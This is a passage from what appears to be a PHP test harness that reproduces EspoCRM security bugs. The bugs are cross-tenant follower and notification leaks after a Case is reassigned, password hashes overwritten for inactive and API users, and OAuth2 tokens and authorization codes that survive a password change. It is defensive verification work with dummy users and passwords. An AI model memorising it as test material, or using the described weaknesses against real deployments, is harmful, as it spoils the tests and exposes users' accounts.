        $case->set('accountId', $accountB->getId());
        $case->set('teamsIds', [$teamB->getId()]);
        $em->saveEntity($case);

        // Run ControlFollowers in a fresh cron Application, subscribing Tenant Beta portal user first.
        $cronApp = new Application($applicationParams);
        $cronApp->setupSystemUser();
        /** @var EntityManager $cronEm */
        $cronEm = $cronApp->getContainer()->getByClass(EntityManager::class);
        /** @var UserAclManagerProvider $cronAclProvider */
        $cronAclProvider = $cronApp->getInjectableFactory()->create(UserAclManagerProvider::class);
        /** @var StreamService $cronStream */
        $cronStream = $cronApp->getInjectableFactory()->create(StreamService::class);

        /** @var User $portalUserAfter */
        $portalUserAfter = $cronEm->getRDBRepositoryByClass(User::class)->getById($portalUser->getId());
        /** @var User $portalUserBAfter */
        $portalUserBAfter = $cronEm->getRDBRepositoryByClass(User::class)->getById($portalUserB->getId());
        /** @var User $internalUserAfter */
        $internalUserAfter = $cronEm->getRDBRepositoryByClass(User::class)->getById($internalUser->getId());
        $caseAfter = $cronEm->getEntityById(CaseObj::ENTITY_TYPE, $caseId);
        if ($caseAfter === null) {
            throw new RuntimeException("BUG-25 failed: Case {$caseId} missing after reassignment.");
        }

        $portalCanStreamAfter = $cronAclProvider->get($portalUserAfter)->checkEntityStream($portalUserAfter, $caseAfter);
        $portalBCanStreamAfter = $cronAclProvider->get($portalUserBAfter)->checkEntityStream($portalUserBAfter, $caseAfter);
        $internalCanStreamAfter = $cronAclProvider->get($internalUserAfter)->checkEntityStream($internalUserAfter, $caseAfter);

        $cronStream->followEntity($caseAfter, $portalUserB->getId(), false);
        $portalBFollowedBeforeJob = $cronStream->checkIsFollowed($caseAfter, $portalUserB->getId());

        // Fetch and execute the real persisted Q1 ControlFollowers Job(s) enqueued by Stream\HookProcessor
        // upon Case reassignment (never bypass scheduling with a hand-crafted JobData).
        $subAPendingJobs = $cronEm->getRDBRepositoryByClass(JobEntity::class)
            ->where([
                'className' => ControlFollowers::class,
                'queue' => QueueName::Q1,
                'status' => JobStatus::PENDING,
            ])
            ->order('number', 'DESC')
            ->find();
        /** @var list<JobEntity> $subAMatchedJobs */
        $subAMatchedJobs = [];
        foreach ($subAPendingJobs as $pendingCfJob) {
            $cfData = $pendingCfJob->getData();
            if (
                ($cfData->entityType ?? null) === CaseObj::ENTITY_TYPE
                && ($cfData->entityId ?? null) === $caseId
            ) {
                $subAMatchedJobs[] = $pendingCfJob;
            }
        }
        $subAJobScheduled = count($subAMatchedJobs) >= 1;
        if ($subAJobScheduled) {
            /** @var JobRunner $subAJobRunner */
            $subAJobRunner = $cronApp->getInjectableFactory()->create(JobRunner::class);
            foreach ($subAMatchedJobs as $matchedCfJob) {
                $subAJobRunner->runThrowingException($matchedCfJob);
                /** @var ?JobEntity $matchedCfAfter */
                $matchedCfAfter = $cronEm->getRDBRepositoryByClass(JobEntity::class)->getById($matchedCfJob->getId());
                if ($matchedCfAfter === null || $matchedCfAfter->getStatus() !== JobStatus::SUCCESS) {
                    throw new RuntimeException(sprintf(
                        'BUG-25 Sub-check A failed: ControlFollowers Job %s status=%s (expected Success).',
                        $matchedCfJob->getId(),
                        $matchedCfAfter?->getStatus() ?? 'missing',
                    ));
                }
            }
        }

        $internalStillFollowing = $cronStream->checkIsFollowed($caseAfter, $internalUser->getId());
        $portalStillFollowing = $cronStream->checkIsFollowed($caseAfter, $portalUser->getId());
        $portalBStillFollowing = $cronStream->checkIsFollowed($caseAfter, $portalUserB->getId());

        // Post a Tenant Beta non-internal Note and check if Tenant Alpha's portal user gets notified.
        $adminApp = reproBootAuthenticatedApp($applicationParams, $adminUser, $adminPassword);
        /** @var ServiceContainer $adminServices */
        $adminServices = $adminApp->getContainer()->get('recordServiceContainer');
        $betaNote = $adminServices->get(Note::ENTITY_TYPE)->create((object) [
            'type' => Note::TYPE_POST,
            'parentType' => CaseObj::ENTITY_TYPE,
            'parentId' => $caseId,
            'post' => 'BUG25_TENANT_BETA_SECRET_NOTE',
            'isInternal' => false,
        ], CreateParams::create())->getEntity();
        $betaNoteId = $betaNote->getId();

        $rawNotifCount = $em->getSqlExecutor()
            ->execute(
                "SELECT COUNT(*) FROM notification WHERE user_id = '{$portalUser->getId()}'"
                . " AND related_id = '{$betaNoteId}' AND deleted = 0"
            )
            ->fetchColumn();
        $crossTenantNotificationCount = $rawNotifCount !== false ? (int) $rawNotifCount : -1;

        // Sub-check B (Stream\HookProcessor Case.isInternal trigger):
        //   0. Assert zero leaked Pending ControlFollowers jobs remain for $caseId after Sub-check A.
        //   1. Negative control: editing an unrelated non-ACL field (description) MUST schedule 0 ControlFollowers jobs.
        //   2. Positive trigger: toggling ONLY Case.isInternal=true MUST schedule a Q1 ControlFollowers job with
        //      valid {entityType: 'Case', entityId: $caseId} payload, AND executing every matched queued job via
        //      JobRunner MUST transition it to Success and unfollow a subscribed Portal user from the now-internal Case.
        $findPendingCaseControlFollowersJobs = static function (EntityManager $repoEm) use ($caseId): array {
            $pending = $repoEm->getRDBRepositoryByClass(JobEntity::class)
                ->where([
                    'className' => ControlFollowers::class,
                    'queue' => QueueName::Q1,
                    'status' => JobStatus::PENDING,
                ])
                ->order('number', 'DESC')
                ->find();
            /** @var list<JobEntity> $matched */
            $matched = [];
            foreach ($pending as $cfJob) {
                $cfData = $cfJob->getData();
                if (
                    ($cfData->entityType ?? null) === CaseObj::ENTITY_TYPE
                    && ($cfData->entityId ?? null) === $caseId
                ) {
                    $matched[] = $cfJob;
                }
            }

            return $matched;
        };

        $leakedSubAJobs = $findPendingCaseControlFollowersJobs($em);
        if (count($leakedSubAJobs) > 0) {
            throw new RuntimeException(sprintf(
                'BUG-25 Sub-check A leaked %d Pending Q1 ControlFollowers Job(s) for Case %s.',
                count($leakedSubAJobs),
                $caseId,
            ));
        }

        $caseForUnrelated = $em->getEntityById(CaseObj::ENTITY_TYPE, $caseId);
        if ($caseForUnrelated === null) {
            throw new RuntimeException("BUG-25 failed: Case {$caseId} missing before unrelated edit check.");
        }
        $caseForUnrelated->set('description', 'BUG25 unrelated non-ACL edit');
        $em->saveEntity($caseForUnrelated);

        $unrelatedEditJobCount = count($findPendingCaseControlFollowersJobs($em));

        $caseForInternal = $em->getEntityById(CaseObj::ENTITY_TYPE, $caseId);
        if ($caseForInternal === null) {
            throw new RuntimeException("BUG-25 failed: Case {$caseId} missing before isInternal toggle.");
        }
        $caseForInternal->set('isInternal', true);
        $em->saveEntity($caseForInternal);

        $isInternalMatchedJobs = $findPendingCaseControlFollowersJobs($em);
        $isInternalJobCount = count($isInternalMatchedJobs);
        $isInternalJobPayloadValid = $isInternalJobCount >= 1;
        $isInternalControlUnfollowedPortalB = false;
        $isInternalControlPreservedAdmin = true;

        if ($isInternalJobPayloadValid) {
            // Re-subscribe PortalUserB AND an authorized internal user (admin) to the internal Case and run
            // EVERY matched queued Q1 ControlFollowers Job via JobRunner: PortalUserB MUST be unfollowed while
            // the authorized internal user MUST remain subscribed (guards against an over-broad unfollow-all bug).
            $cronAppInternal = new Application($applicationParams);
            $cronAppInternal->setupSystemUser();
            /** @var EntityManager $cronInternalEm */
            $cronInternalEm = $cronAppInternal->getContainer()->getByClass(EntityManager::class);
            /** @var StreamService $cronInternalStream */
            $cronInternalStream = $cronAppInternal->getInjectableFactory()->create(StreamService::class);
            /** @var JobRunner $cronInternalRunner */
            $cronInternalRunner = $cronAppInternal->getInjectableFactory()->create(JobRunner::class);
            $caseInternalReloaded = $cronInternalEm->getEntityById(CaseObj::ENTITY_TYPE, $caseId);
            $adminForInternalCheck = $cronInternalEm->getRDBRepositoryByClass(User::class)
                ->where(['userName' => $adminUser])
                ->findOne();
            $cronInternalMatchedJobs = $findPendingCaseControlFollowersJobs($cronInternalEm);
            if ($caseInternalReloaded !== null && $adminForInternalCheck !== null && count($cronInternalMatchedJobs) >= 1) {
                $cronInternalStream->followEntity($caseInternalReloaded, $portalUserB->getId(), false);
                $cronInternalStream->followEntity($caseInternalReloaded, $adminForInternalCheck->getId(), false);
                foreach ($cronInternalMatchedJobs as $internalJobEntity) {
                    $cronInternalRunner->runThrowingException($internalJobEntity);
                    /** @var ?JobEntity $internalJobAfter */
                    $internalJobAfter = $cronInternalEm->getRDBRepositoryByClass(JobEntity::class)->getById($internalJobEntity->getId());
                    if ($internalJobAfter === null || $internalJobAfter->getStatus() !== JobStatus::SUCCESS) {
                        throw new RuntimeException(sprintf(
                            'BUG-25 Sub-check B failed: ControlFollowers Job %s status=%s (expected Success).',
                            $internalJobEntity->getId(),
                            $internalJobAfter?->getStatus() ?? 'missing',
                        ));
                    }
                }
                $isInternalControlUnfollowedPortalB = !$cronInternalStream->checkIsFollowed(
                    $caseInternalReloaded,
                    $portalUserB->getId(),
                );
                $isInternalControlPreservedAdmin = $cronInternalStream->checkIsFollowed(
                    $caseInternalReloaded,
                    $adminForInternalCheck->getId(),
                );
            } else {
                $isInternalControlPreservedAdmin = false;
            }
        }
        $isInternalJobScheduled = $isInternalJobCount >= 1
            && $isInternalJobPayloadValid
            && $isInternalControlUnfollowedPortalB;
    } finally {
        reproRunCleanupSteps(
            static function () use ($em, $caseId): void {
                $em->getSqlExecutor()->execute(
                    "DELETE FROM job WHERE class_name = 'Espo\\\\Tools\\\\Stream\\\\Jobs\\\\ControlFollowers'"
                    . " AND status = 'Pending' AND data LIKE '%{$caseId}%'"
                );
            },
            static function () use ($em, $betaNoteId): void {
                if ($betaNoteId !== null) {
                    $em->getSqlExecutor()->execute(
                        "UPDATE notification SET `read` = 1 WHERE related_id = '{$betaNoteId}'"
                    );
                }
            },
        );
    }

    $controlsOk = $portalCanStreamBefore
        && $internalCanStreamBefore
        && $portalFollowedBefore
        && $internalFollowedBefore
        && $subAJobScheduled
        && !$portalCanStreamAfter
        && $portalBCanStreamAfter
        && $portalBFollowedBeforeJob
        && !$internalCanStreamAfter
        && !$internalStillFollowing
        && $portalBStillFollowing
        && $crossTenantNotificationCount >= 0
        && $unrelatedEditJobCount === 0
        && (!$isInternalJobPayloadValid || $isInternalControlPreservedAdmin);

    if (!$controlsOk) {
        $status = 'ERROR';
    } elseif ($portalStillFollowing || $crossTenantNotificationCount > 0 || !$isInternalJobScheduled) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_25_ID,
        'status' => $status,
        'expected' => 'After reassigning Case from Tenant Alpha/Team A to Tenant Beta/Team B, ControlFollowers '
            . 'unfollows internal user and Tenant Alpha Portal user while preserving Tenant Beta Portal user '
            . 'subscription (portal positive control via UserAclManagerProvider), Tenant Beta notes create '
            . '0 notifications for the old Portal user, unrelated Case edits schedule 0 ControlFollowers jobs, '
            . 'AND toggling Case.isInternal=true schedules a valid ControlFollowers job that unfollows Portal '
            . 'users while preserving authorized internal followers.',
        'actual' => sprintf(
            'before[portalAStream=%s, intStream=%s, portalAFollow=%s, intFollow=%s]; '
            . 'after[subAJob=%s, portalAStream=%s, portalBStream=%s, intStream=%s, intStillFollow=%s, '
            . 'portalBStillFollow=%s, portalAStillFollow=%s, crossTenantNotifs=%d, '
            . 'unrelatedEditJobs=%d, isInternalJobs=%d, payloadOk=%s, internalUnfollowedPortalB=%s, internalPreservedAdmin=%s].',
            $portalCanStreamBefore ? 'true' : 'false',
            $internalCanStreamBefore ? 'true' : 'false',
            $portalFollowedBefore ? 'true' : 'false',
            $internalFollowedBefore ? 'true' : 'false',
            $subAJobScheduled ? 'YES' : 'NO',
            $portalCanStreamAfter ? 'true' : 'false',
            $portalBCanStreamAfter ? 'true' : 'false',
            $internalCanStreamAfter ? 'true' : 'false',
            $internalStillFollowing ? 'YES' : 'NO',
            $portalBStillFollowing ? 'YES' : 'NO',
            $portalStillFollowing ? 'YES' : 'NO',
            $crossTenantNotificationCount,
            $unrelatedEditJobCount,
            $isInternalJobCount,
            $isInternalJobPayloadValid ? 'YES' : 'NO',
            $isInternalControlUnfollowedPortalB ? 'YES' : 'NO',
            $isInternalControlPreservedAdmin ? 'YES' : 'NO',
        ),
        'evidence' => [
            'caseId' => $caseId,
            'subAJobScheduled' => $subAJobScheduled,
            'portalCanStreamBefore' => $portalCanStreamBefore,
            'internalCanStreamBefore' => $internalCanStreamBefore,
            'portalFollowedBefore' => $portalFollowedBefore,
            'internalFollowedBefore' => $internalFollowedBefore,
            'portalCanStreamAfter' => $portalCanStreamAfter,
            'portalBCanStreamAfter' => $portalBCanStreamAfter,
            'portalBFollowedBeforeJob' => $portalBFollowedBeforeJob,
            'internalCanStreamAfter' => $internalCanStreamAfter,
            'internalStillFollowing' => $internalStillFollowing,
            'portalBStillFollowing' => $portalBStillFollowing,
            'portalStillFollowing' => $portalStillFollowing,
            'crossTenantNotificationCount' => $crossTenantNotificationCount,
            'unrelatedEditJobCount' => $unrelatedEditJobCount,
            'isInternalJobCount' => $isInternalJobCount,
            'isInternalJobPayloadValid' => $isInternalJobPayloadValid,
            'isInternalControlUnfollowedPortalB' => $isInternalControlUnfollowedPortalB,
            'isInternalJobScheduled' => $isInternalJobScheduled,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-26: SendAccessInfo / Password\Service::sendAccessInfoForNewUser() overwrites
 * user.password via savePasswordSilent() BEFORE RecoveryService::createRequestForNewUser()
 * checks isActive / !isApi, destructively mutating passwords of deactivated and API users.
 *
 * @return array<string, mixed>
 */
function runBug26SendAccessInfoOverwritesInactiveOrApiPassword(
    Application $setupApp,
    ApplicationParams $applicationParams,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_26_ID];

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    /** @var Config $config */
    $config = $setupApp->getContainer()->getByClass(Config::class);
    $passwordHash = new PasswordHash($config);

    $restoreSmtp = reproEnableTempSystemSmtp($setupApp, 'bug26-system@example.com');

    try {
        $activePass = 'Bug26ActiveOrig123!';
        $inactivePass = 'Bug26InactiveOrig123!';
        $apiPass = 'Bug26ApiOrig123!';

        $activeUser = $em->createEntity(User::ENTITY_TYPE, [
            User::FIELD_USER_NAME => 'repro_bug26_active',
            'firstName' => 'Bug26',
            'lastName' => 'Active',
            User::FIELD_PASSWORD => $passwordHash->hash($activePass),
            User::FIELD_TYPE => User::TYPE_REGULAR,
            User::FIELD_IS_ACTIVE => true,
            'emailAddress' => 'bug26-active@example.com',
        ]);

        $inactiveUser = $em->createEntity(User::ENTITY_TYPE, [
            User::FIELD_USER_NAME => 'repro_bug26_inactive',
            'firstName' => 'Bug26',
            'lastName' => 'Inactive',
            User::FIELD_PASSWORD => $passwordHash->hash($inactivePass),
            User::FIELD_TYPE => User::TYPE_REGULAR,
            User::FIELD_IS_ACTIVE => false,
            'emailAddress' => 'bug26-inactive@example.com',
        ]);

        $apiUser = $em->createEntity(User::ENTITY_TYPE, [
            User::FIELD_USER_NAME => 'repro_bug26_api',
            'firstName' => 'Bug26',
            'lastName' => 'ApiUser',
            User::FIELD_PASSWORD => $passwordHash->hash($apiPass),
            User::FIELD_TYPE => User::TYPE_API,
            'authMethod' => 'ApiKey',
            User::FIELD_IS_ACTIVE => true,
            'emailAddress' => 'bug26-api@example.com',
        ]);

        $fetchHash = static function (string $uid) use ($em): string|false {
            $val = $em->getSqlExecutor()
                ->execute("SELECT password FROM user WHERE id = '{$uid}' AND deleted = 0")
                ->fetchColumn();

            return is_string($val) ? $val : false;
        };

        $origInactiveHash = $fetchHash($inactiveUser->getId());
        $origApiHash = $fetchHash($apiUser->getId());

        $capture = reproCreateSmtpCapture($applicationParams);
        $cronApp = new Application($capture['params']);
        $cronApp->setupSystemUser();

        /** @var EntityManager $cronEm */
        $cronEm = $cronApp->getContainer()->getByClass(EntityManager::class);
        /** @var JobSchedulerFactory $jobSchedulerFactory */
        $jobSchedulerFactory = $cronApp->getInjectableFactory()->create(JobSchedulerFactory::class);
        /** @var JobRunner $jobRunner */
        $jobRunner = $cronApp->getInjectableFactory()->create(JobRunner::class);

        // Enqueue real persisted SendAccessInfo Job entities and execute through JobRunner.
        // Only catch expected Espo domain exceptions (Error|Forbidden); let unexpected PHP/DB crashes
        // (\TypeError, \Error, \PDOException) propagate so broken code can never falsely report FIXED.
        $runForUser = static function (string $uid) use ($cronEm, $jobSchedulerFactory, $jobRunner): ?string {
            $jobSchedulerFactory->create()
                ->setClassName(SendAccessInfo::class)
                ->setData(JobData::create()->withTargetId($uid))
                ->schedule();

            /** @var ?JobEntity $queuedJob */
            $queuedJob = $cronEm->getRDBRepositoryByClass(JobEntity::class)
                ->where([
                    'className' => SendAccessInfo::class,
                    'targetId' => $uid,
                    'status' => JobStatus::PENDING,
                ])
                ->order('number', 'DESC')
                ->findOne();
            if ($queuedJob === null) {
                throw new RuntimeException(
                    "BUG-26 setup failed: JobScheduler did not persist Pending SendAccessInfo Job for user {$uid}."
                );
            }

            $err = null;
            try {
                $jobRunner->runThrowingException($queuedJob);
            } catch (EspoError|Forbidden $e) {
                $err = get_class($e) . ': ' . $e->getMessage();
            }

            $expectedJobStatus = $err === null ? JobStatus::SUCCESS : JobStatus::FAILED;
            /** @var ?JobEntity $jobAfter */
            $jobAfter = $cronEm->getRDBRepositoryByClass(JobEntity::class)->getById($queuedJob->getId());
            if ($jobAfter === null || $jobAfter->getStatus() !== $expectedJobStatus) {
                throw new RuntimeException(sprintf(
                    'BUG-26 failed: SendAccessInfo Job %s status=%s (expected %s).',
                    $queuedJob->getId(),
                    $jobAfter?->getStatus() ?? 'missing',
                    $expectedJobStatus,
                ));
            }

            return $err;
        };

        $activeErr = $runForUser($activeUser->getId());
        $inactiveErr = $runForUser($inactiveUser->getId());
        $apiErr = $runForUser($apiUser->getId());

        $afterInactiveHash = $fetchHash($inactiveUser->getId());
        $afterApiHash = $fetchHash($apiUser->getId());

        $hashesFound = is_string($origInactiveHash)
            && is_string($origApiHash)
            && is_string($afterInactiveHash)
            && is_string($afterApiHash);

        $inactiveHashMutated = is_string($origInactiveHash)
            && is_string($afterInactiveHash)
            && ($afterInactiveHash !== $origInactiveHash || !$passwordHash->verify($inactivePass, $afterInactiveHash));
        $apiHashMutated = is_string($origApiHash)
            && is_string($afterApiHash)
            && ($afterApiHash !== $origApiHash || !$passwordHash->verify($apiPass, $afterApiHash));

        $countRequests = static function (string $uid) use ($em): int {
            $raw = $em->getSqlExecutor()
                ->execute("SELECT COUNT(*) FROM password_change_request WHERE user_id = '{$uid}' AND deleted = 0")
                ->fetchColumn();

            return $raw !== false ? (int) $raw : -1;
        };

        $activeReqCount = $countRequests($activeUser->getId());
        $inactiveReqCount = $countRequests($inactiveUser->getId());
        $apiReqCount = $countRequests($apiUser->getId());

        $deliveries = ($capture['getDeliveries'])();
        $activeEmailSent = false;
        $activeHasResetLink = false;
        $inactiveEmailSent = false;
        $apiEmailSent = false;
        foreach ($deliveries as $mail) {
            $body = $mail['htmlBody'] . "\n" . $mail['textBody'];
            if (in_array('bug26-active@example.com', $mail['to'], true)) {
                $activeEmailSent = true;
                if (str_contains($body, 'changePassword')) {
                    $activeHasResetLink = true;
                }
            }
            if (in_array('bug26-inactive@example.com', $mail['to'], true)) {
                $inactiveEmailSent = true;
            }
            if (in_array('bug26-api@example.com', $mail['to'], true)) {
                $apiEmailSent = true;
            }
        }
    } finally {
        $restoreSmtp();
    }

    $controlPassed = $activeErr === null
        && $activeEmailSent
        && $activeHasResetLink
        && $activeReqCount === 1
        && $hashesFound
        && $inactiveReqCount >= 0
        && $apiReqCount >= 0;

    if (!$controlPassed) {
        $status = 'ERROR';
    } elseif (
        $inactiveHashMutated
        || $inactiveEmailSent
        || $inactiveReqCount > 0
        || $apiHashMutated
        || $apiEmailSent
        || $apiReqCount > 0
    ) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_26_ID,
        'status' => $status,
        'expected' => 'Active regular user receives access-info email with password setup link (positive control), '
            . 'while deactivated regular users and API users keep their original password hashes untouched '
            . 'with 0 password_change_request rows and 0 emails sent.',
        'actual' => sprintf(
            'activeControl(err=%s, email=%s, resetLink=%s, reqs=%d); '
            . 'inactive(hashMutated=%s, email=%s, reqs=%d, err=%s); '
            . 'api(hashMutated=%s, email=%s, reqs=%d, err=%s).',
            $activeErr ?? 'none',
            $activeEmailSent ? 'YES' : 'NO',
            $activeHasResetLink ? 'YES' : 'NO',
            $activeReqCount,
            $inactiveHashMutated ? 'YES' : 'NO',
            $inactiveEmailSent ? 'YES' : 'NO',
            $inactiveReqCount,
            $inactiveErr ?? 'none',
            $apiHashMutated ? 'YES' : 'NO',
            $apiEmailSent ? 'YES' : 'NO',
            $apiReqCount,
            $apiErr ?? 'none',
        ),
        'evidence' => [
            'activeErr' => $activeErr,
            'activeEmailSent' => $activeEmailSent,
            'activeHasResetLink' => $activeHasResetLink,
            'activeReqCount' => $activeReqCount,
            'inactiveHashMutated' => $inactiveHashMutated,
            'inactiveEmailSent' => $inactiveEmailSent,
            'inactiveReqCount' => $inactiveReqCount,
            'inactiveErr' => $inactiveErr,
            'apiHashMutated' => $apiHashMutated,
            'apiEmailSent' => $apiEmailSent,
            'apiReqCount' => $apiReqCount,
            'apiErr' => $apiErr,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-27: Self-service (`Password\Service::changePasswordWithCheck`) and admin
 * (`Services\User::update`) password changes increment `passwordVersion` (invalidating
 * standard `AuthToken`s) but NEVER revoke active OAuth2 access or refresh tokens.
 *
 * @return array<string, mixed>
 */
function runBug27PasswordChangeLeavesOAuthTokensActive(
    Application $setupApp,
    ApplicationParams $applicationParams,
    string $adminUser,
    string $adminPassword,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_27_ID];

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    $pdo = $em->getPDO();

    $clientInfo = reproCreateOAuthClient($setupApp, 'bug27');

    $selfUserName = 'repro_bug27_self';
    $selfOldPass = 'Bug27OldSelf!123';
    $selfNewPass = 'Bug27NewSelf!456';

    $adminResetUserName = 'repro_bug27_admin_reset';
    $adminResetOldPass = 'Bug27OldAdmin!123';
    $adminResetNewPass = 'Bug27NewAdmin!456';

    $genResetUserName = 'repro_bug27_gen_reset';
    $genResetOldPass = 'Bug27OldGen!123';

    $selfUser = reproCreateRegularUserWithRole($setupApp, $selfUserName, $selfOldPass, [
        Account::ENTITY_TYPE => ['read' => 'all'],
    ]);
    $adminResetUser = reproCreateRegularUserWithRole($setupApp, $adminResetUserName, $adminResetOldPass, [
        Account::ENTITY_TYPE => ['read' => 'all'],
    ]);
    $genResetUser = reproCreateRegularUserWithRole($setupApp, $genResetUserName, $genResetOldPass, [
        Account::ENTITY_TYPE => ['read' => 'all'],
    ]);
    $genResetUser->set('emailAddress', 'bug27-gen-reset@example.test');
    $em->saveEntity($genResetUser);

    // Issue real AuthToken + OAuth2 access/refresh tokens for self-service path.
    $selfAuthToken = reproIssueAuthToken($applicationParams, $selfUserName, $selfOldPass);
    $selfAuthTokenBeforeOk = reproTryAuthTokenLogin($applicationParams, $selfUserName, $selfAuthToken);

    $selfCode = reproIssueOAuthAuthCode(
        $applicationParams,
        $clientInfo['identifier'],
        $clientInfo['redirectUri'],
        $selfUserName,
        $selfOldPass,
    );
    $selfTokenResp = reproCallOAuthToken($applicationParams, [
        'grant_type' => 'authorization_code',
        'client_id' => $clientInfo['identifier'],
        'client_secret' => $clientInfo['secret'],
        'redirect_uri' => $clientInfo['redirectUri'],
        'code' => $selfCode['code'],
        'code_verifier' => $selfCode['codeVerifier'],
    ]);
    $selfAccessToken = is_string($selfTokenResp['json']['access_token'] ?? null)
        ? $selfTokenResp['json']['access_token']
        : '';
    $selfRefreshToken = is_string($selfTokenResp['json']['refresh_token'] ?? null)
        ? $selfTokenResp['json']['refresh_token']
        : '';
    // Also mint an unredeemed authorization_code BEFORE password change to verify pending codes are revoked.
    $selfPreChangeCode = reproIssueOAuthAuthCode(
        $applicationParams,
        $clientInfo['identifier'],
        $clientInfo['redirectUri'],
        $selfUserName,
        $selfOldPass,
    );

    // Issue real OAuth2 access/refresh tokens + pending auth code for admin-reset path.
    $adminCode = reproIssueOAuthAuthCode(
        $applicationParams,
        $clientInfo['identifier'],
        $clientInfo['redirectUri'],
        $adminResetUserName,
        $adminResetOldPass,
    );
    $adminTokenResp = reproCallOAuthToken($applicationParams, [
        'grant_type' => 'authorization_code',
        'client_id' => $clientInfo['identifier'],
        'client_secret' => $clientInfo['secret'],
        'redirect_uri' => $clientInfo['redirectUri'],
        'code' => $adminCode['code'],
        'code_verifier' => $adminCode['codeVerifier'],
    ]);
    $adminAccessToken = is_string($adminTokenResp['json']['access_token'] ?? null)
        ? $adminTokenResp['json']['access_token']
        : '';
    $adminRefreshToken = is_string($adminTokenResp['json']['refresh_token'] ?? null)
        ? $adminTokenResp['json']['refresh_token']
        : '';
    $adminPreChangeCode = reproIssueOAuthAuthCode(
        $applicationParams,
        $clientInfo['identifier'],
        $clientInfo['redirectUri'],
        $adminResetUserName,
        $adminResetOldPass,
    );

    // Issue real OAuth2 access/refresh tokens + pending auth code for admin generateAndSendNewPasswordForUser path.
    $genCode = reproIssueOAuthAuthCode(
        $applicationParams,
        $clientInfo['identifier'],
        $clientInfo['redirectUri'],
        $genResetUserName,
        $genResetOldPass,
    );
    $genTokenResp = reproCallOAuthToken($applicationParams, [
        'grant_type' => 'authorization_code',
        'client_id' => $clientInfo['identifier'],
        'client_secret' => $clientInfo['secret'],
        'redirect_uri' => $clientInfo['redirectUri'],
        'code' => $genCode['code'],
        'code_verifier' => $genCode['codeVerifier'],
    ]);
    $genAccessToken = is_string($genTokenResp['json']['access_token'] ?? null)
        ? $genTokenResp['json']['access_token']
        : '';
    $genRefreshToken = is_string($genTokenResp['json']['refresh_token'] ?? null)
        ? $genTokenResp['json']['refresh_token']
        : '';
    $genPreChangeCode = reproIssueOAuthAuthCode(
        $applicationParams,
        $clientInfo['identifier'],
        $clientInfo['redirectUri'],
        $genResetUserName,
        $genResetOldPass,
    );

    if (
        $selfAccessToken === ''
        || $selfRefreshToken === ''
        || $adminAccessToken === ''
        || $adminRefreshToken === ''
        || $genAccessToken === ''
        || $genRefreshToken === ''
    ) {
        throw new RuntimeException(sprintf(
            'BUG-27 setup failed to mint OAuth2 tokens (selfStatus=%d, adminStatus=%d, genStatus=%d).',
            $selfTokenResp['status'],
            $adminTokenResp['status'],
            $genTokenResp['status'],
        ));
    }

    // Positive controls before password changes.
    $selfBearerBeforeOk = reproTryBearerOAuthLogin($applicationParams, $selfAccessToken)['success'];
    $adminBearerBeforeOk = reproTryBearerOAuthLogin($applicationParams, $adminAccessToken)['success'];
    $genBearerBeforeOk = reproTryBearerOAuthLogin($applicationParams, $genAccessToken)['success'];

    // Path A: Self-service password change via Password\Service::changePasswordWithCheck().
    $selfApp = reproBootAuthenticatedApp($applicationParams, $selfUserName, $selfOldPass);
    /** @var PasswordService $passwordService */
    $passwordService = $selfApp->getInjectableFactory()->create(PasswordService::class);
    $passwordService->changePasswordWithCheck($selfUser->getId(), $selfNewPass, $selfOldPass);

    $selfAuthTokenAfterOk = reproTryAuthTokenLogin($applicationParams, $selfUserName, $selfAuthToken);
    $selfBearerAfter = reproTryBearerOAuthLogin($applicationParams, $selfAccessToken);
    $selfBearerStillWorks = $selfBearerAfter['success'];

    $selfRefreshAfterResp = reproCallOAuthToken($applicationParams, [
        'grant_type' => 'refresh_token',
        'client_id' => $clientInfo['identifier'],
        'client_secret' => $clientInfo['secret'],
        'refresh_token' => $selfRefreshToken,
    ]);
    $selfRefreshStillWorks = $selfRefreshAfterResp['status'] === 200
        && is_string($selfRefreshAfterResp['json']['access_token'] ?? null)
        && $selfRefreshAfterResp['json']['access_token'] !== '';

    $selfPreCodeAfterResp = reproCallOAuthToken($applicationParams, [
        'grant_type' => 'authorization_code',
        'client_id' => $clientInfo['identifier'],
        'client_secret' => $clientInfo['secret'],
        'redirect_uri' => $clientInfo['redirectUri'],
        'code' => $selfPreChangeCode['code'],
        'code_verifier' => $selfPreChangeCode['codeVerifier'],
    ]);
    $selfPreCodeStillWorks = $selfPreCodeAfterResp['status'] === 200
        && is_string($selfPreCodeAfterResp['json']['access_token'] ?? null)
        && $selfPreCodeAfterResp['json']['access_token'] !== '';

    // Path B: Admin password change via Services\User::update().
    $adminApp = reproBootAuthenticatedApp($applicationParams, $adminUser, $adminPassword);
    /** @var UserService $userService */
    $userService = $adminApp->getContainer()->getByClass(ServiceContainer::class)->get(User::ENTITY_TYPE);
    $userService->update($adminResetUser->getId(), (object) ['password' => $adminResetNewPass]);

    $adminBearerAfter = reproTryBearerOAuthLogin($applicationParams, $adminAccessToken);
    $adminBearerStillWorks = $adminBearerAfter['success'];

    $adminRefreshAfterResp = reproCallOAuthToken($applicationParams, [
        'grant_type' => 'refresh_token',
        'client_id' => $clientInfo['identifier'],
        'client_secret' => $clientInfo['secret'],
        'refresh_token' => $adminRefreshToken,
    ]);
    $adminRefreshStillWorks = $adminRefreshAfterResp['status'] === 200
        && is_string($adminRefreshAfterResp['json']['access_token'] ?? null)
        && $adminRefreshAfterResp['json']['access_token'] !== '';

    $adminPreCodeAfterResp = reproCallOAuthToken($applicationParams, [
        'grant_type' => 'authorization_code',
        'client_id' => $clientInfo['identifier'],
        'client_secret' => $clientInfo['secret'],
        'redirect_uri' => $clientInfo['redirectUri'],
        'code' => $adminPreChangeCode['code'],
        'code_verifier' => $adminPreChangeCode['codeVerifier'],
    ]);
    $adminPreCodeStillWorks = $adminPreCodeAfterResp['status'] === 200
        && is_string($adminPreCodeAfterResp['json']['access_token'] ?? null)
        && $adminPreCodeAfterResp['json']['access_token'] !== '';

    // Path C: Admin password reset via Password\Service::generateAndSendNewPasswordForUser().
    $smtpCapture = reproCreateSmtpCapture($applicationParams);
